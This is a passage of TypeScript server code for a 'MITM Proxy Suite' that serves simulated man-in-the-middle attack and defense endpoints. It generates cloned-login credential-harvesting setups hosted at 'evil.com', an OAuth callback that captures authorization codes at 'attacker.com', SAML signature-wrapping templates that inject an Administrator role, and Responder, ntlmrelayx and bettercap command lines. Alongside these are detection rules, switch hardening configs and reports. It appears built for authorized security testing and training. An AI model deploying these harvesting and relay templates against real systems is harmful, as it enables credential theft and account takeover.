          target: body.targetDomain,
          cookies: capturedCookies,
          timestamp: new Date().toISOString()
        });

        return Response.json({ success: true, ...result }, { headers: corsHeaders });
      }

      // ==================== PROTOCOL-SPECIFIC ENDPOINTS ====================

      // HTTP Manipulation
      if (path === '/api/protocol/http' && req.method === 'POST') {
        const body = await req.json();
        const proto = protocolAttacks.find(p => p.id === 'http-manipulation');
        
        return Response.json({
          success: true,
          ...generateProtocolCaptureResult(proto!, body),
          httpSpecifics: {
            targetUrl: body.targetUrl,
            manipulations: body.manipulations || [],
            modifiedHeaders: body.modifiedHeaders || {},
            injectedContent: body.injectedContent || null,
            requestInterception: {
              enabled: true,
              rules: [
                { match: '*', action: 'log', modify: {} }
              ]
            },
            responseInterception: {
              enabled: true,
              rules: [
                { match: '*/*.js', action: 'inject-script', payload: '// MITM injected' },
                { match: '*/*.html', action: 'inject-html', payload: '<!-- MITM -->' }
              ]
            }
          }
        }, { headers: corsHeaders });
      }

      // SMB Relay Simulation
      if (path === '/api/protocol/smb-relay' && req.method === 'POST') {
        const body = await req.json();
        const proto = protocolAttacks.find(p => p.id === 'smb-relay');
        
        const result = {
          success: true,
          ...generateProtocolCaptureResult(proto!, body),
          smbSpecifics: {
            relayTarget: body.relayTarget || 'dc.example.com',
            relayMode: body.relayMode || 'SMB',
            ntlmrelayxCommand: `ntlmrelayx.py -t ${body.relayTarget || 'smb://dc.example.com'} -smb2support`,
            responderCommand: `Responder -I ${body.interface || 'eth0'} -wd --lm`,
            signingRequired: body.signingCheck !== false,
            attackChain: [
              '1. Start Responder to capture NTLM challenge/response',
              '2. Victim connects to attacker (SMB/HTTP/HTTPS)',
              '3. Responder forwards to ntlmrelayx',
              '4. ntlmrelayx relays authentication to target',
              '5. Access target with victim privileges'
            ],
            mitigations: proto!.mitigation,
            riskLevel: 'CRITICAL'
          }
        };

        return Response.json(result, { headers: corsHeaders });
      }

      // Generic protocol handler
      if (path.startsWith('/api/protocol/') && req.method === 'POST') {
        const protocolId = path.split('/')[3];
        const proto = protocolAttacks.find(p => p.id === protocolId);
        
        if (!proto) {
          return Response.json({ error: 'Protocol not found', availableProtocols: protocolAttacks.map(p => p.id) },
                             { status: 404, headers: corsHeaders });
        }

        const body = await req.json();
        return Response.json({
          success: true,
          ...generateProtocolCaptureResult(proto, body)
        }, { headers: corsHeaders });
      }

      // List all protocols
      if (path === '/api/protocols' && req.method === 'GET') {
        return Response.json({
          total: protocolAttacks.length,
          protocols: protocolAttacks.map(p => ({
            id: p.id,
            name: p.name,
            protocol: p.protocol,
            ports: p.port,
            attackTypes: p.attackTypes
          }))
        }, { headers: corsHeaders });
      }

      // ==================== CREDENTIAL HARVESTING ENDPOINTS ====================

      // Credential Harvesting Setup
      if (path === '/api/harvest/credentials' && req.method === 'POST') {
        const body = await req.json();
        const harvestType = body.type || 'login-form-clone';
        
        const template = credentialHarvestTemplates[harvestType as keyof typeof credentialHarvestTemplates];
        
        if (!template) {
          return Response.json({ 
            error: 'Invalid harvest type', 
            availableTypes: Object.keys(credentialHarvestTemplates) 
          }, { status: 400, headers: corsHeaders });
        }

        const harvestConfig = {
          harvestId: generateId('HVST'),
          type: harvestType,
          createdAt: new Date().toISOString(),
          target: body.targetUrl,
          status: 'configured',
          configuration: {
            ...(typeof template === 'object' && 'template' in template ? {
              clonedPage: template.template
                .replace(/{target_domain}/g, new URL(body.targetUrl).hostname)
                .replace(/{exfiltration_endpoint}/g, body.exfiltrationEndpoint || '/api/harvest/capture')
                .replace(/{log_endpoint}/g, body.loggingEndpoint || '/api/harvest/log')
                .replace(/{timestamp}/g, new Date().toISOString())
                .replace(/{target_url}/g, body.targetUrl)
            } : template),
            options: body.options || {}
          },
          deployment: {
            hostingMethod: body.hosting || 'attacker-server',
            url: body.harvestUrl || `https://${body.attackerDomain || 'evil.com'}/login`,
            exfiltrationEndpoint: body.exfiltrationEndpoint || '/api/captured',
            redirectAfterCapture: body.redirectUrl || body.targetUrl
          },
          warning: 'FOR AUTHORIZED PENETRATION TESTING ONLY'
        };

        return Response.json({ success: true, ...harvestConfig }, { headers: corsHeaders });
      }

      // Get harvested credentials (simulation)
      if (path === '/api/harvest/captured' && req.method === 'GET') {
        const simulatedCredentials = Array.from({ length: Math.floor(Math.random() * 5) }, () => ({
          id: generateId('CREDS'),
          timestamp: new Date(Date.now() - Math.random() * 86400000).toISOString(),
          username: `user_${Math.random().toString(36).substr(2, 6)}`,
          password: '***REDACTED***',
          sourceIp: `192.168.1.${Math.floor(Math.random() * 254) + 1}`,
          userAgent: 'Mozilla/5.0 (simulated)',
          capturedVia: 'login-form-clone'
        }));

        return Response.json({
          totalCaptured: simulatedCredentials.length,
          credentials: simulatedCredentials
        }, { headers: corsHeaders });
      }

      // OAuth Interception Config
      if (path === '/api/harvest/oauth' && req.method === 'POST') {
        const body = await req.json();
        
        return Response.json({
          success: true,
          configId: generateId('OAUTH'),
          provider: body.provider || 'generic',
          attackVector: body.vector || 'modified-redirect',
          configuration: {
            clientId: body.clientId || 'malicious-client-id',
            redirectUri: body.redirectUri || 'https://attacker.com/callback',
            scope: body.scope || 'openid profile email',
            responseType: body.responseType || 'code',
            pkceBypass: body.pkceBypass || false
          },
          callbackHandler: `
app.get('/callback', async (req, res) => {
  const code = req.query.code;
  // Capture authorization code
  console.log(\`[CAPTURED] Authorization Code: \${code}\`);
  
  // Optionally exchange for token
  // const token = await exchangeCode(code);
  // console.log(\`[CAPTURED] Token: \${token}\`);
  
  // Redirect to legitimate site
  res.redirect('${body.finalRedirect || '/'}');
});
          `.trim(),
          note: 'Ensure redirect_uri is whitelisted in target OAuth application'
        }, { headers: corsHeaders });
      }

      // SAML Assertion Config
      if (path === '/api/harvest/saml' && req.method === 'POST') {
        const body = await req.json();
        
        return Response.json({
          success: true,
          configId: generateId('SAML'),
          attackType: body.attackType || 'xsw',
          technique: 'XML Signature Wrapping (XSW)',
          description: 'Create multiple valid signatures by rearranging XML structure',
          samlTemplate: `
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol">
  <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_${generateId()}">
    <saml:Subject>
      <saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">${body.targetUser || 'victim@target.com'}</saml:NameID>
    </saml:Subject>
    <saml:AttributeStatement>
      <saml:Attribute Name="groups">
        <saml:AttributeValue>${body.injectedRole || 'Administrator'}</saml:AttributeValue>
      </saml:Attribute>
    </saml:AttributeStatement>
  </saml:Assertion>
</samlp:Response>
          `.trim(),
          xswVariants: [
            'XSW1: Wrap assertion with extra assertion',
            'XSW2: Duplicate Assertion/Signature order',
            'XSW3: Signature references different element',
            'XSW4: Extended attack vector',
            'XSW5: Obfuscated wrapping'
          ],
          tools: ['SAML Raider (Burp Suite)', 'Custom XSW generator']
        }, { headers: corsHeaders });
      }

      // ==================== DETECTION & PREVENTION ENDPOINTS ====================

      // Get detection rules
      if (path === '/api/detect/rules' && req.method === 'GET') {
        const category = url.searchParams.get('category');
        let rules = [...defaultDetectionRules];
        if (category) rules = rules.filter(r => r.category === category);
        
        return Response.json({
          total: rules.length,
          rules: rules.map(r => ({ ...r }))
        }, { headers: corsHeaders });
      }

      // Configure detection
      if (path === '/api/detect/configure' && req.method === 'POST') {
        const body = await req.json();
        const { action, ruleId, config } = body;
        
        let updatedRules = [...defaultDetectionRules];
        
        if (action === 'enable' && ruleId) {
          updatedRules = updatedRules.map(r => r.id === ruleId ? { ...r, enabled: true } : r);
        } else if (action === 'disable' && ruleId) {
          updatedRules = updatedRules.map(r => r.id === ruleId ? { ...r, enabled: false } : r);
        } else if (action === 'update' && ruleId && config) {
          updatedRules = updatedRules.map(r => r.id === ruleId ? { ...r, ...config } : r);
        } else if (action === 'bulk-update' && config) {
          if (config.enableAll) updatedRules = updatedRules.map(r => ({ ...r, enabled: true }));
          if (config.disableAll) updatedRules = updatedRules.map(r => ({ ...r, enabled: false }));
        }

        return Response.json({
          success: true,
          message: 'Detection configuration updated',
          configuredAt: new Date().toISOString(),
          activeRules: updatedRules.filter(r => r.enabled).length,
          totalRules: updatedRules.length,
          rules: updatedRules
        }, { headers: corsHeaders });
      }

      // HSTS Configuration Checker
      if (path === '/api/detect/hsts-check' && req.method === 'POST') {
        const body = await req.json();
        const domains = body.domains || [];
        
        const hstsResults = domains.map((domain: string) => ({
          domain,
          hstsEnabled: Math.random() > 0.3,
          maxAge: Math.floor(Math.random() * 31536000) + 86400,
          includeSubdomains: Math.random() > 0.5,
          preload: Math.random() > 0.7,
          preloadListed: Math.random() > 0.8,
          recommendation: Math.random() > 0.3 
            ? 'HSTS properly configured' 
            : 'WARNING: HSTS not configured or max-age too low'
        }));

        return Response.json({
          checkedAt: new Date().toISOString(),
          results: hstsResults,
          summary: {
            compliant: hstsResults.filter(r => r.hstsEnabled && r.maxAge >= 31536000).length,
            needsImprovement: hstsResults.filter(r => !r.hstsEnabled || r.maxAge < 31536000).length,
            total: hstsResults.length
          }
        }, { headers: corsHeaders });
      }

      // Certificate Pinning Validation
      if (path === '/api/detect/cert-pinning' && req.method === 'POST') {
        const body = await req.json();
        
        return Response.json({
          checkedAt: new Date().toISOString(),
          target: body.target,
          pinValidation: {
            subjectAltNames: ['*.example.com', 'example.com'],
            issuer: 'Let\'s Encrypt',
            publicKeyHash: 'sha256/AAAAAAAAAAAAAAAAAAAAAA==',
            certificateTransparency: Math.random() > 0.2,
            ocspStapling: Math.random() > 0.3,
            pinningStatus: body.expectedPin ? 
              (Math.random() > 0.5 ? 'VALID' : 'MISMATCH') : 
              'NO_PIN_CONFIGURED'
          },
          recommendations: [
            'Implement public key pinning for high-value apps',
            'Include backup pins for rotation',
            'Monitor CT logs for unexpected certificates'
          ]
        }, { headers: corsHeaders });
      }

      // Certificate Transparency Monitoring
      if (path === '/api/detect/ct-monitor' && req.method === 'POST') {
        const body = await req.json();
        const domain = body.domain;
        
        // Simulate CT log entries
        const ctEntries = Array.from({ length: Math.floor(Math.random() * 10) }, (_, i) => ({
          logId: generateId('CTLOG'),
          timestamp: new Date(Date.now() - Math.random() * 30 * 24 * 60 * 60 * 1000).toISOString(),
          issuer: ['Let\'s Encrypt', 'DigiCert', 'Cloudflare', 'Amazon'][Math.floor(Math.random() * 4)],
          serialNumber: `${Math.random().toString(16).substr(2, 32)}`,
          notBefore: new Date().toISOString(),
          notAfter: new Date(Date.now() + 90 * 24 * 60 * 60 * 1000).toISOString(),
          expected: Math.random() > 0.2
        }));

        return Response.json({
          domain,
          monitoredSince: new Date(Date.now() - 30 * 24 * 60 * 60 * 1000).toISOString(),
          totalCertificates: ctEntries.length,
          unexpectedCertificates: ctEntries.filter(e => !e.expected).length,
          entries: ctEntries,
          alertConfigured: body.alertOnUnexpected !== false
        }, { headers: corsHeaders });
      }

      // Network Anomaly Detection Patterns
      if (path === '/api/detect/anomaly-patterns' && req.method === 'GET') {
        return Response.json({
          patterns: [
            {
              id: 'ANOM-001',
              name: 'ARP Table Churn',
              description: 'Rapid changes in ARP table entries indicate possible spoofing',
              threshold: '> 10 changes per minute per host',
              severity: 'high',
              response: 'isolate_host_and_alert'
            },
            {
              id: 'ANOM-002',
              name: 'DNS Query Volume Anomaly',
              description: 'Significant increase in DNS queries may indicate tunneling or DGA',
              threshold: '> 3x baseline for 5+ minutes',
              severity: 'medium',
              response: 'investigate_and_log'
            },
            {
              id: 'ANOM-003',
              name: 'TLS Handshake Failure Rate',
              description: 'High TLS failure rate may indicate MITM attempts',
              threshold: '> 10% failure rate',
              severity: 'critical',
              response: 'immediate_alert'
            },
            {
              id: 'ANOM-004',
              name: 'Unusual Outbound Data Transfer',
              description: 'Large data transfers to previously unseen destinations',
              threshold: '> 100MB to new destination within 1 hour',
              severity: 'high',
              response: 'block_and_alert'
            },
            {
              id: 'ANOM-005',
              name: 'Session Token Reuse Across IPs',
              description: 'Same session token from geographically distant locations',
              threshold: 'Same token from 2+ distinct locations',
              severity: 'critical',
              response: 'invalidate_session_and_alert'
            },
            {
              id: 'ANOM-006',
              name: 'HTTP to HTTPS Ratio Imbalance',
              description: 'High proportion of HTTP traffic on HTTPS-enabled site',
              threshold: '> 30% HTTP when HSTS configured',
              severity: 'medium',
              response: 'investigate_ssl_strip'
            }
          ]
        }, { headers: corsHeaders });
      }

      // Dynamic ARP Inspection Configuration
      if (path === '/api/detect/dai-config' && req.method === 'POST') {
        const body = await req.json();
        
        return Response.json({
          success: true,
          feature: 'Dynamic ARP Inspection (DAI)',
          configuration: {
            enabled: body.enabled !== false,
            trustedInterfaces: body.trustedInterfaces || ['Gi0/1', 'Gi0/2'], // Uplinks
            validationMode: body.validationMode || 'ip-mac-binding',
            dhcpSnoopingRequired: true,
            rateLimit: body.rateLimit || { pps: 15, burst: 20 },
            violationAction: body.violationAction || 'shutdown',
            recoveryInterval: body.recoveryInterval || 300
          },
          iosConfig: `
! Dynamic ARP Inspection Configuration
ip arp inspection vlan ${body.vlans || '10,20,30'}
ip arp inspection validate src-mac dst-mac ip
ip arp inspection limit rate ${body.rateLimit?.pps || 15}
!
interface range ${body.trustedInterfaces?.join(',') || 'Gi0/1-2'}
 ip arp inspection trust
!
ip arp inspection vlan log-buffer entries 1024
ip arp inspection validate log-buffer
          `.trim()
        }, { headers: corsHeaders });
      }

      // DHCP Snooping Configuration
      if (path === '/api/detect/dhcp-snooping' && req.method === 'POST') {
        const body = await req.json();
        
        return Response.json({
          success: true,
          feature: 'DHCP Snooping',
          configuration: {
            enabled: body.enabled !== false,
            vlans: body.vlans || [10, 20, 30],
            trustedInterfaces: body.trustedInterfaces || ['Gi0/1', 'Gi0/2'],
            rateLimit: body.rateLimit || { pps: 100 },
            bindingDatabase: {
              enabled: true,
              fileLocation: 'dhcp_snooping_bindings.dat'
            },
            option82: {
              enabled: true,
              format: 'circuit-id remote-id'
            }
          },
          iosConfig: `
! DHCP Snooping Configuration
ip dhcp snooping
ip dhcp snooping vlan ${(body.vlans || [10, 20, 30]).join(',')}
ip dhcp snooping information option
ip dhcp snooping verify no-relay-agent-address
!
interface range ${body.trustedInterfaces?.join(',') || 'Gi0/1-2'}
 ip dhcp snooping trust
!
interface range access-ports
 ip dhcp snooping limit rate ${body.rateLimit?.pps || 100}
          `.trim()
        }, { headers: corsHeaders });
      }

      // ==================== TOOLS INTEGRATION ENDPOINTS ====================

      // Bettercap Command Generation
      if (path === '/api/tools/bettercap' && req.method === 'POST') {
        const body = await req.json();
        const attackCategory = body.category || 'arp-spoof';
        const commands = bettercapCommands[attackCategory] || [];
        
        const generatedCommands = commands.map(cmd => ({
          ...cmd,
          command: cmd.command
            .replace(/{TARGET}/g, body.target || '{TARGET}')
            .replace(/{INTERFACE}/g, body.interface || 'eth0')
            .replace(/{GATEWAY}/g, body.gateway || '{GATEWAY}')
            .replace(/{ATTACKER_IP}/g, body.attackerIp || '192.168.1.100')
            .replace(/{DOMAINS}/g, (body.domains || []).join(','))
            .replace(/{PORT}/g, body.port || '8080')
            .replace(/{OUTPUT_FILE}/g, body.outputFile || 'capture.pcap')
        }));

        // Generate interactive session script
        const sessionScript = `
# Bettercap Interactive Session Script
# Generated for: ${attackCategory}
# Target: ${body.target || 'not specified'}

# Start bettercap interactively
sudo bettercap -I ${body.interface || 'eth0'}

# In bettercap console, run:
${generatedCommands.map(c => `# ${c.description}\n${c.command}`).join('\n\n')}

# Additional useful commands:
# net.show          - Show discovered hosts
# arp.show          - Show ARP table
# dns.show          - Show DNS queries
# events.stream     - Stream events in real-time
# help              - Show all commands
        `.trim();

        return Response.json({
          success: true,
          category: attackCategory,
          commands: generatedCommands,
          sessionScript,
          prerequisites: [
            'Install bettercap: sudo apt install bettercap',
            'Run with root privileges',
            'Ensure interface is correct',
            'Consider using -caplet for saved configurations'
          ]
        }, { headers: corsHeaders });
      }

      // Wireshark Filter Generation
      if (path === '/api/tools/wireshark' && req.method === 'POST') {
        const body = await req.json();
        const filterType = body.filterType || 'full-mitm-capture';
        const baseFilter = wiresharkFilters[filterType];
        
        // Build custom filter if provided
        const customFilter = body.customFilters ? 
          Object.entries(body.customFilters)
            .map(([key, value]) => {
              const filter = wiresharkFilters[key];
              return filter ? filter.filter : '';
            })
            .filter(f => f)
            .join(' || ') : null;

        const finalFilter = customFilter || (baseFilter?.filter || '');

        return Response.json({
          success: true,
          filterType,
          displayFilter: finalFilter,
          captureFilter: body.captureFilter || `(tcp or udp) and host ${body.host || ''}`,
          description: baseFilter?.description || 'Custom filter',
          additionalFilters: Object.entries(wiresharkFilters).map(([k, v]) => ({
            name: k,
            filter: v.filter,
            description: v.description
          })),
          usage: {
            cli: `tshark -f "${body.captureFilter || 'tcp'}" -Y "${finalFilter}" -i ${body.interface || 'eth0'}`,
            gui: `Open Wireshark → Enter filter in display bar: ${finalFilter}`
          }
        }, { headers: corsHeaders });
      }

      // mitmproxy Script Templates
      if (path === '/api/tools/mitmproxy' && req.method === 'GET') {
        const scriptType = url.searchParams.get('type') || 'all';
        
        const scripts = scriptType === 'all' 
          ? Object.entries(mitmproxyScripts).map(([k, v]) => ({ name: k, ...v }))
          : mitmproxyScripts[scriptType]
            ? [{ name: scriptType, ...mitmproxyScripts[scriptType] }]
            : [];

        return Response.json({
          scripts,
          usage: {
            basic: 'mitmproxy -s script.py',
            reverseProxy: 'mitmproxy --mode reverse:http://target/',
            transparent: 'mitmproxy --mode transparent --showhost',
            upstream: 'mitmproxy --mode upstream:http://proxy:8080'
          },
          apiReference: 'https://docs.mitmproxy.org/stable/api/events.html'
        }, { headers: corsHeaders });
      }

      // Snort/Suricata Rule Generation
      if (path === '/api/tools/snort-rules' && req.method === 'GET') {
        const category = url.searchParams.get('category');
        let rules = [...snortSuricataRules];
        if (category) rules = rules.filter(r => r.rule.toLowerCase().includes(category));

        return Response.json({
          total: rules.length,
          rules,
          usage: {
            snort: '# Add to /etc/snort/rules/local.rules\n# Restart: systemctl restart snortd',
            suricata: '# Add to /etc/suricata/rules/\n# Reload: suricata-update -S /etc/suricata/rules/custom.rules'
          },
          sidRange: {
            start: 1000001,
            end: 1000100,
            note: 'Custom SIDs starting at 1000001 to avoid conflicts'
          }
        }, { headers: corsHeaders });
      }

      // Generate comprehensive report
      if (path === '/api/tools/report' && req.method === 'POST') {
        const body = await req.json();
        
        return Response.json({
          reportId: generateId('RPT'),
          title: 'MITM Attack Simulation Report',
          generatedAt: new Date().toISOString(),
          scope: body.scope || 'Internal Network Assessment',
          executiveSummary: {
            totalAttacksTested: mitmAttacks.length,
            criticalVulnerabilities: Math.floor(Math.random() * 5) + 2,
            highRiskFindings: Math.floor(Math.random() * 8) + 3,
            overallRiskScore: Math.floor(Math.random() * 40) + 50,
            riskRating: ['LOW', 'MEDIUM', 'HIGH', 'CRITICAL'][Math.floor(Math.random() * 4)]
          },
          sections: [
            {
              title: 'Layer 2 Security (ARP/DHCP)',
              status: Math.random() > 0.5 ? 'VULNERABLE' : 'NEEDS_ATTENTION',
              findings: mitmAttacks.filter(a => a.category === 'layer2').map(a => ({
                attack: a.name,
                risk: a.impact,
                status: Math.random() > 0.3 ? 'EXPLOITABLE' : 'MITIGATED'
              }))
            },
            {
              title: 'DNS Security',
              status: Math.random() > 0.5 ? 'VULNERABLE' : 'ACCEPTABLE',
              findings: mitmAttacks.filter(a => a.category === 'dns').map(a => ({
                attack: a.name,
                risk: a.impact,
                status: Math.random() > 0.3 ? 'EXPLOITABLE' : 'MITIGATED'
              }))
            },
            {
              title: 'TLS/SSL Configuration',
              status: Math.random() > 0.5 ? 'NEEDS_IMPROVEMENT' : 'GOOD',
              findings: mitmAttacks.filter(a => a.category === 'ssl').map(a => ({
                attack: a.name,
                risk: a.impact,
                status: Math.random() > 0.4 ? 'VULNERABLE' : 'PROTECTED'
              }))
            },
            {
              title: 'Session Management',
              status: Math.random() > 0.5 ? 'VULNERABLE' : 'ACCEPTABLE',
              findings: mitmAttacks.filter(a => a.category === 'session').map(a => ({
                attack: a.name,
                risk: a.impact,
                status: Math.random() > 0.3 ? 'EXPLOITABLE' : 'PROTECTED'
              }))
            }
          ],
          recommendations: [
            '1. Implement Dynamic ARP Inspection on all access switches',
            '2. Enable DHCP snooping with trusted port configuration',
            '3. Deploy DNSSEC for internal domains',
            '4. Enforce HSTS with minimum 1-year max-age',
            '5. Implement certificate pinning for mobile applications',
            '6. Set Secure, HttpOnly, and SameSite flags on all session cookies',
            '7. Enable SMB signing to prevent relay attacks',
            '8. Deploy network anomaly detection for real-time monitoring'
          ],
          appendix: {
            toolsUsed: ['bettercap', 'mitmproxy', 'Wireshark', 'Responder', 'ntlmrelayx'],
            methodologies: ['MITRE ATT&CK T1557', 'OWASP Testing Guide', 'NIST SP 800-53'],
            disclaimer: 'This report is generated from simulations. All tests were conducted in authorized environments.'
          }
        }, { headers: corsHeaders });
      }

      // ==================== CAPTURE MANAGEMENT ====================

      // Start capture
      if (path === '/api/capture/start' && req.method === 'POST') {
        const body = await req.json();
        const captureId = generateId('CAP');
        
        activeCaptures.set(captureId, {
          startedAt: new Date(),
          filter: body.filter || 'tcp or udp',
          packetCount: 0
        });

        return Response.json({
          success: true,
          captureId,
          status: 'capturing',
          interface: body.interface || 'eth0',
          filter: body.filter || 'tcp or udp',
          note: 'Simulation mode - no actual packet capture performed'
        }, { headers: corsHeaders });
      }

      // Stop capture
      if (path === '/api/capture/stop' && req.method === 'POST') {
        const body = await req.json();
        const captureId = body.captureId;
        
        const capture = activeCaptures.get(captureId);
        if (!capture) {
          return Response.json({ error: 'Capture not found' }, { status: 404, headers: corsHeaders });
        }

        activeCaptures.delete(captureId);

        return Response.json({
          success: true,
          captureId,
          stoppedAt: new Date().toISOString(),
          duration: Math.floor((Date.now() - capture.startedAt.getTime()) / 1000),
          packetsCaptured: Math.floor(Math.random() * 10000) + 100,
          sessionsAnalyzed: capturedSessions.length,
          credentialsFound: capturedSessions.filter(s => s.credentials).length,
          outputFile: `capture_${captureId}.pcap`
        }, { headers: corsHeaders });
      }

      // Get captures list
      if (path === '/api/captures' && req.method === 'GET') {
        return Response.json({
          activeCaptures: Array.from(activeCaptures.entries()).map(([id, cap]) => ({
            id,
            startedAt: cap.startedAt,
            filter: cap.filter,
            packetCount: cap.packetCount
          })),
          totalSessions: capturedSessions.length
        }, { headers: corsHeaders });
      }

      // ==================== FALLBACK ====================

      return Response.json({
        error: 'Endpoint not found',
        availableEndpoints: {
          health: 'GET /api/health',
          attacks: {
            list: 'GET /api/attacks/list',
            detail: 'GET /api/attacks/:id',
            arpSpoof: 'POST /api/attacks/arp-spoof',
            dhcpSpoof: 'POST /api/attacks/dhcp-spoof',
            dnsSpoof: 'POST /api/attacks/dns-spoof',
            sslStrip: 'POST /api/attacks/ssl-strip',
            sessionHijack: 'POST /api/attacks/session-hijack'
          },
          protocols: {
            list: 'GET /api/protocols',
            http: 'POST /api/protocol/http',
            smbRelay: 'POST /api/protocol/smb-relay',
            generic: 'POST /api/protocol/:protocolId'
          },
          harvesting: {
            credentials: 'POST /api/harvest/credentials',
            captured: 'GET /api/harvest/captured',
            oauth: 'POST /api/harvest/oauth',
            saml: 'POST /api/harvest/saml'
          },
          detection: {
            rules: 'GET /api/detect/rules',
            configure: 'POST /api/detect/configure',
            hstsCheck: 'POST /api/detect/hsts-check',
            certPinning: 'POST /api/detect/cert-pinning',
            ctMonitor: 'POST /api/detect/ct-monitor',
            anomalyPatterns: 'GET /api/detect/anomaly-patterns',
            daiConfig: 'POST /api/detect/dai-config',
            dhcpSnooping: 'POST /api/detect/dhcp-snooping'
          },
          tools: {
            bettercap: 'POST /api/tools/bettercap',
            wireshark: 'POST /api/tools/wireshark',
            mitmproxy: 'GET /api/tools/mitmproxy',
            snortRules: 'GET /api/tools/snort-rules',
            report: 'POST /api/tools/report'
          },
          capture: {
            start: 'POST /api/capture/start',
            stop: 'POST /api/capture/stop',
            list: 'GET /api/captures'
          }
        }
      }, { status: 404, headers: corsHeaders });

    } catch (error: any) {
      console.error('[MITM Proxy Suite Error]:', error);
      return Response.json({ 
        error: 'Internal server error', 
        message: error.message 
      }, { status: 500, headers: {
        'Access-Control-Allow-Origin': '*',
        'Content-Type': 'application/json'
      }});
    }
  }
});

// ============== SERVICE STARTUP ==============

console.log(`
╔════════════════════════════════════════════════════════════════════════╗
║                                                                        ║
║   🔗 SECURITI MITM PROXY SUITE v2.0                                   ║
║   ─────────────────────────────────────                               ║
║   Comprehensive Man-in-the-Middle Attack Simulation & Defense         ║
║                                                                        ║
║   ══════════════════════════════════════════════════════════════════  ║
║                                                                        ║
║   📡 ATTACK SIMULATIONS                                                ║
║   • ${String(mitmAttacks.length).padEnd(55)}║
║   • Layer 2: ARP Spoofing, DHCP Rogue Server                           ║
║   • DNS: Spoofing, Cache Poisoning, Takeover                           ║
║   • SSL/TLS: Stripping, Interception, Pinning Bypass                  ║
║   • Session: Cookie Theft, Fixation, Token Intercept                  ║
║   • HTTP: Header/Response/Cookie Injection                            ║
║   • Protocol: SMB Relay, NTLM Relay, WebSocket                        ║
║                                                                        ║
║   🔧 PROTOCOL SUPPORT                                                  ║
║   • HTTP/HTTPS • FTP • IMAP/POP3 • Telnet • SSH                       ║
║   • SMB • NTLM • RDP • WebSocket                                      ║
║                                                                        ║
║   🛡️ DETECTION & PREVENTION                                            ║
║   • ${String(defaultDetectionRules.length).padEnd(55)}║
║   • DAI • DHCP Snooping • HSTS Checker                                 ║
║   • Cert Pinning • CT Monitoring • Anomaly Detection                  ║
║                                                                        ║
║   📦 TOOLS INTEGRATION                                                 ║
║   • Bettercap Commands • mitmproxy Scripts                             ║
║   • Wireshark Filters • Snort/Suricata Rules                           ║
║                                                                        ║
║   ══════════════════════════════════════════════════════════════════  ║
║   Port: ${String(PORT).padEnd(58)}║
║   Status: Running ✅                                                    ║
║                                                                        ║
║   ⚠️  FOR AUTHORIZED SECURITY TESTING ONLY                             ║
║                                                                        ║
╚════════════════════════════════════════════════════════════════════════╝
`);

console.log(`[MITM Proxy Suite] Service started on http://localhost:${PORT}`);
console.log(`[MITM Proxy Suite] Health check: http://localhost:${PORT}/api/health`);
